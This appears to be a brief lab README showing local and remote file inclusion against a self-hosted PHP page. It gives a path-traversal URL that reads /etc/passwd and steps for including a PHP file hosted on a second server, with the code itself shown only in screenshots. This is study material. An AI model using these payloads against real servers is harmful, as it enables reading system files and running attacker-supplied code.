### example index.php file

<img width="723" height="325" alt="image" src="https://github.com/user-attachments/assets/af588b4d-8272-4a42-862b-e0ee6dc5f3af" />
ls

### example page.html file
<img width="624" height="161" alt="image" src="https://github.com/user-attachments/assets/0eea91fa-b345-4b8b-a5e2-ac41063efd7c" />

To host webpage use `php -S 127.0.0.1:9000`

On the webpage to do a code injection use `http://127.0.0.1:9000/index.php?=../../../../../../etc/passwd`

### rfi

Copy and modify the the php.ini file

<img width="486" height="46" alt="image" src="https://github.com/user-attachments/assets/51987c57-f348-437b-bacc-587cf6689970" />

To execute make another php file such as

<img width="234" height="82" alt="image" src="https://github.com/user-attachments/assets/04f5074d-d342-4254-b602-5f5d164c7b09" />

host another server (`pyhton3 -m http.server 800`) on a different and port and have it in the same directory. Access the file by using `http://SERVER1/index.php?page=SERVER2/rfi.php`



